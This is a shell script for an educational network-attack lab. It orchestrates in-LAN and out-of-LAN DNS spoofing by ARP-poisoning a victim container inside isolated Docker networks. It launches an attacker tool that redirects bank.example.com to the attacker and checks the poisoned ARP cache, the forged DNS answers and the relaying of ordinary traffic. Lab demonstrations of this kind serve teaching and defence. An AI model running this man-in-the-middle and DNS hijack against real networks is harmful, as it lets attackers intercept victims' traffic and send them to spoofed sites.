# DNS cache-spoofing scenarios.
# Sourced by ./demo; relies on the helpers in lib.sh.
#
# Like attacks/arp.sh, this only has to define a `run <action>` function;
# ./demo discovers this file automatically, so `./demo dns <action>` just works.
#
# Two scenarios, both staged entirely inside the route-less Docker lab:
#
#   inlan   The DNS server is on the victim's segment. The attack impersonates
#           the DNS server directly (attacks the victim's ARP entry for it).
#
#   outlan  The DNS server is off-segment, on a SECOND internal network (`wan`)
#           reached only through a router. The attack impersonates the GATEWAY
#           (the victim's next hop) instead, and the tool forwards the
#           non-spoofed queries on across the router. Both segments are
#           `internal: true`, so there is still no route off the host.
#
# Each scenario also runs a forwarding proof: it captures the victim's query
# frame for a NON-spoofed domain and shows it is addressed to the ATTACKER's MAC
# while the lookup still returns the real answer -- i.e. the attacker relayed it
# on, so normal (non-hijacked) traffic keeps working.

DNSSRV=172.30.0.53             # the in-LAN DNS server we impersonate  (inlan)
GW=172.30.0.254               # the gateway we impersonate            (outlan)
UPSTREAM=172.31.0.53          # off-segment DNS server, reached via the gateway (outlan)
GW_WAN=172.31.0.254           # the gateway's wan-side address (for the return route)
WANNET=172.31.0.0/24
REDIRECT=172.30.0.100          # where the hijacked domain should point (the attacker)
SPOOFED=bank.example.com       # domain we hijack
BANK_REAL=172.30.0.10          # its real answer
CONTROL=safe.example.net       # domain we leave alone (proves spoofing is selective)
CONTROL_REAL=172.30.0.30       # its real answer
ATTACKER_DNS=lab-attacker-dns  # name of the detached attacker container

# ---------------------------------------------------------------------------
# lab bring-up
# ---------------------------------------------------------------------------

# in-LAN: just the DNS server + the victim (attacker started on demand).
up_inlan() {
  docker compose up -d --build dns-server victim >/dev/null
  docker compose build attacker >/dev/null
  sleep 1
}

# out-of-LAN: the router, the off-segment DNS server, and the victim. Because
# both segments are internal, a container's default route (via Docker's bridge
# .1) is a dead end off its own segment, so we wire the two nets together by
# hand: the victim learns how to reach wan, the DNS server how to reach back.
up_outlan() {
  docker compose up -d --build gateway upstream-dns victim >/dev/null
  docker compose build attacker >/dev/null
  docker exec lab-victim       ip route replace "$WANNET" via "$GW" 2>/dev/null \
    || echo "WARN: could not add the wan route on lab-victim"
  docker exec lab-upstream-dns ip route replace "$NET" via "$GW_WAN" 2>/dev/null \
    || echo "WARN: could not add the return route on lab-upstream-dns"
  sleep 1
}

# Flush neighbour caches so a rerun starts clean and the "Before" snapshot is
# not a leftover poison from a previous run. `all` because the gateway is
# dual-homed (more than one interface).
reset_caches_dns() {   # <container-short>...
  for c in "$@"; do
    docker exec "lab-$c" ip neigh flush all 2>/dev/null \
      || echo "WARN: could not flush cache on lab-$c (needs NET_ADMIN)"
  done
}

# ---------------------------------------------------------------------------
# lookups
# ---------------------------------------------------------------------------

# A lookup the VICTIM performs against a DNS server IP. `+short` prints just the
# answer. Querying the server IP explicitly is enough: the attack poisons the
# victim's ARP entry for the relevant next hop, so the query frame still lands
# on the attacker.
victim_dig() {   # <server-ip> <domain>
  # `|| true`: a lookup can legitimately get no answer (e.g. cache in flux); do
  # not let that abort the script, which runs under `set -euo pipefail`.
  docker exec lab-victim dig +short +time=2 +tries=2 @"$1" "$2" A 2>/dev/null \
    | head -n1 || true
}

show_dns() {   # <server-ip> <domain>
  local ans; ans=$(victim_dig "$1" "$2")
  echo "   DNS: $2 -> ${ans:-<no answer>}"
}

# dig the hijacked domain, retrying briefly: right after the flip the entry can
# still be settling, and the first forged reply is also what pins it REACHABLE.
dig_spoofed() {   # <server-ip> ; echoes the answer once it is the forged IP
  local i ans
  for i in $(seq 1 5); do
    ans=$(victim_dig "$1" "$SPOOFED")
    [[ "$ans" == "$REDIRECT" ]] && { echo "$ans"; return 0; }
    sleep 1
  done
  echo "$ans"
}

# ---------------------------------------------------------------------------
# attacker lifecycle
# ---------------------------------------------------------------------------

# Start the real DNS-spoofing tool in the background. It sniffs forever, so its
# lifetime is controlled from here (spoof_down removes the container).
#   args: <--in-lan|--out-lan> <impersonate-ip>
spoof_up() {
  docker rm -f "$ATTACKER_DNS" >/dev/null 2>&1 || true
  docker compose run -d -T --name "$ATTACKER_DNS" attacker \
    python lab/dns_attack.py --network "$NET" \
      --victim "$VICTIM" --impersonate "$2" "$1" \
      --redirect "$REDIRECT" --spoof "$SPOOFED" >/dev/null
}
spoof_down() { docker rm -f "$ATTACKER_DNS" >/dev/null 2>&1 || true; }

# The attacker container's MAC (the one the poison forges into the victim's cache).
attacker_mac() {
  docker inspect "$ATTACKER_DNS" \
    -f '{{range .NetworkSettings.Networks}}{{.MacAddress}}{{end}}' 2>/dev/null
}

# MAC of the gateway's LABNET interface. The gateway is dual-homed, so its eth0
# may be either side (Docker orders interfaces by attachment, not by name);
# real_mac's "eth0" assumption is wrong for it. Pick the interface that actually
# carries the labnet address $GW -- that is the MAC the victim's ARP entry for
# the gateway holds.
gateway_lan_mac() {
  local dev
  dev=$(docker exec lab-gateway ip -o -4 addr show 2>/dev/null \
        | awk -v ip="$GW" 'index($4, ip"/")==1 {print $2}' || true)
  [[ -n "$dev" ]] && docker exec lab-gateway cat "/sys/class/net/$dev/address" 2>/dev/null
}

# Wait (up to ~25s) until the victim's ARP entry for <watched-ip> points at the
# ATTACKER's mac, i.e. the background poisoning has actually taken hold. This
# covers the attacker's discovery sweep (~4s) plus the first poison rounds.
# Matching the attacker's mac specifically (not just "not the real one") avoids
# returning on a transient incomplete/FAILED entry during ARP re-resolution.
wait_poison() {   # <watched-ip> <attacker-mac>
  local i neigh
  for i in $(seq 1 25); do
    neigh=$(docker exec lab-victim ip neigh show "$1" 2>/dev/null || true)
    if echo "$neigh" | grep -qi "$2"; then
      return 0
    fi
    sleep 1
  done
  return 1
}

# ---------------------------------------------------------------------------
# forwarding proof
# ---------------------------------------------------------------------------

# Capture ONE outgoing query frame for <domain> (sent to <server-ip>) on the
# victim and report its destination MAC, together with the answer the lookup
# returns. When the ARP is poisoned the destination MAC is the ATTACKER's: the
# frame physically goes to the attacker, not to the real next hop. Retries a few
# times because a non-spoofed reply (from the real MAC) heals the poisoned entry,
# so a later frame may briefly go direct before the poisoner re-asserts.
#   args: <server-ip> <domain> <attacker-mac>
#   prints "<dst-mac>|<answer>"
forward_proof() {
  local server="$1" domain="$2" amac="$3"
  local i dmac ans capfile tpid
  for i in $(seq 1 6); do
    capfile=$(mktemp)
    # -e prints link-layer addresses; -c 1 stops after the one query frame.
    docker exec lab-victim timeout 6 tcpdump -eni eth0 -c 1 \
      "udp and dst port 53 and dst host $server" >"$capfile" 2>/dev/null &
    tpid=$!
    sleep 1                          # let tcpdump bind before the query goes out
    ans=$(victim_dig "$server" "$domain")
    wait "$tpid" 2>/dev/null || true
    # A -e line is "<ts> <src-mac> > <dst-mac>, ethertype ...": the 2nd MAC-shaped
    # token is the destination. (The timestamp's colons are not a full 6-byte MAC.)
    dmac=$(grep -oiE '([0-9a-f]{2}:){5}[0-9a-f]{2}' "$capfile" | sed -n 2p || true)
    rm -f "$capfile"
    [[ -n "$dmac" && "$dmac" == "$amac" ]] && break
    sleep 1                          # entry may have healed; let it re-poison
  done
  echo "${dmac}|${ans}"
}

# Run the forwarding proof for the control domain and print the verdict.
#   args: <server-ip> <attacker-mac> <real-next-hop-mac> <next-hop-label>
prove_forwarding() {
  local server="$1" amac="$2" nhmac="$3" label="$4"
  echo "   querying $CONTROL (not spoofed) and watching where its frame goes..."
  local out dmac ans
  out=$(forward_proof "$server" "$CONTROL" "$amac")
  dmac=${out%%|*}
  ans=${out##*|}
  echo "   query frame dst mac = ${dmac:-<none captured>}"
  echo "     the attacker's mac = $amac"
  echo "     real $label mac = $nhmac"
  echo "   DNS: $CONTROL -> ${ans:-<no answer>}"
  if [[ "$dmac" == "$amac" && "$ans" == "$CONTROL_REAL" ]]; then
    pass "FORWARDED ($CONTROL's query went to the ATTACKER, yet still resolved to"
    pass "           $CONTROL_REAL => the attacker relayed it on; normal traffic works)"
  elif [[ "$ans" == "$CONTROL_REAL" ]]; then
    echo "   ($CONTROL resolved to $CONTROL_REAL, but the capture did not catch a"
    echo "    poisoned frame (the ARP entry had healed at send time). Rerun to retry.)"
  else
    echo "   ($CONTROL -> ${ans:-<no answer>}; expected the real $CONTROL_REAL)"
  fi
}

# ---------------------------------------------------------------------------
# scenarios
# ---------------------------------------------------------------------------

dns_inlan() {
  up_inlan
  reset_caches_dns victim dns-server
  local dmac; dmac=$(real_mac dns-server)

  say "IN-LAN DNS SPOOF — impersonate the DNS server ($DNSSRV), hijack $SPOOFED -> $REDIRECT"
  echo "   DNS server's real mac = $dmac"
  echo "   legit answers:  $SPOOFED -> $BANK_REAL   |   $CONTROL -> $CONTROL_REAL (control; not spoofed)"

  # Warm the victim's ARP entry for the DNS server so the forged gratuitous
  # replies overwrite an existing neighbour (Linux updates existing entries from
  # unsolicited replies), which makes the flip crisp.
  docker exec lab-victim ping -c1 -W1 "$DNSSRV" >/dev/null 2>&1 || true

  say "Before"
  check victim "$DNSSRV" "$dmac" "victim's ARP cache for the DNS server"
  show_dns "$DNSSRV" "$SPOOFED"
  show_dns "$DNSSRV" "$CONTROL"

  say "Attack"
  spoof_up --in-lan "$DNSSRV"
  echo "   attacker launched; waiting for the ARP poison to land..."
  local amac; amac=$(attacker_mac)
  wait_poison "$DNSSRV" "$amac" || echo "   (poison not detected yet; showing current state anyway)"
  sleep 2   # let a couple of poison rounds settle the entry before we measure

  say "During the attack"
  # Query the hijacked domain FIRST: its forged reply comes from our MAC and so
  # pins the victim's poisoned neighbour entry REACHABLE, so the ARP snapshot
  # just below reflects the real, poisoned state rather than a transient.
  local bank_ans; bank_ans=$(dig_spoofed "$DNSSRV")
  check victim "$DNSSRV" "$dmac" "victim's ARP cache for the DNS server"
  echo "   DNS: $SPOOFED -> ${bank_ans:-<no answer>}"
  if [[ "$bank_ans" == "$REDIRECT" ]]; then
    pass "SPOOFED   ($SPOOFED now resolves to the attacker's $REDIRECT, not $BANK_REAL)"
  else
    echo "   ($SPOOFED -> ${bank_ans:-<no answer>}; expected the forged $REDIRECT)"
  fi

  say "Forwarding proof — non-spoofed traffic still works"
  prove_forwarding "$DNSSRV" "$amac" "$dmac" "DNS server"

  spoof_down
  say "Attacker stopped"
}

dns_outlan() {
  up_outlan
  reset_caches_dns victim gateway upstream-dns
  local gmac; gmac=$(gateway_lan_mac)

  say "OUT-OF-LAN DNS SPOOF — DNS server ($UPSTREAM) is off-segment, reached via the gateway ($GW)"
  echo "   we impersonate the GATEWAY (the victim's next hop), not the DNS server"
  echo "   gateway's real mac = $gmac"
  echo "   legit answers:  $SPOOFED -> $BANK_REAL   |   $CONTROL -> $CONTROL_REAL (control; not spoofed)"

  # Warm the victim's ARP entry for the gateway, same reasoning as in-LAN.
  docker exec lab-victim ping -c1 -W1 "$GW" >/dev/null 2>&1 || true

  say "Before"
  check victim "$GW" "$gmac" "victim's ARP cache for the gateway"
  show_dns "$UPSTREAM" "$SPOOFED"
  show_dns "$UPSTREAM" "$CONTROL"

  say "Attack"
  spoof_up --out-lan "$GW"
  echo "   attacker launched; waiting for the ARP poison to land..."
  local amac; amac=$(attacker_mac)
  wait_poison "$GW" "$amac" || echo "   (poison not detected yet; showing current state anyway)"
  sleep 2

  say "During the attack"
  local bank_ans; bank_ans=$(dig_spoofed "$UPSTREAM")
  check victim "$GW" "$gmac" "victim's ARP cache for the gateway"
  echo "   DNS: $SPOOFED -> ${bank_ans:-<no answer>}"
  if [[ "$bank_ans" == "$REDIRECT" ]]; then
    pass "SPOOFED   ($SPOOFED now resolves to the attacker's $REDIRECT, not $BANK_REAL)"
  else
    echo "   ($SPOOFED -> ${bank_ans:-<no answer>}; expected the forged $REDIRECT)"
  fi

  say "Forwarding proof — non-spoofed traffic still works (relayed off-segment)"
  # The frame goes to the attacker; the attacker forwards it to the real gateway,
  # which routes it across `wan` to the off-segment DNS server and back.
  prove_forwarding "$UPSTREAM" "$amac" "$gmac" "gateway   "

  spoof_down
  say "Attacker stopped"
}

# Entry point ./demo calls: ./demo dns <action>
run() {
  case "${1:-}" in
    inlan)   dns_inlan ;;
    outlan)  dns_outlan ;;
    up)      up_inlan;  docker compose ps ;;
    up-out)  up_outlan; docker compose ps ;;
    down)    spoof_down; lab_down ;;
    *) echo "dns: action must be one of: inlan | outlan | up | up-out | down"; exit 2 ;;
  esac
}
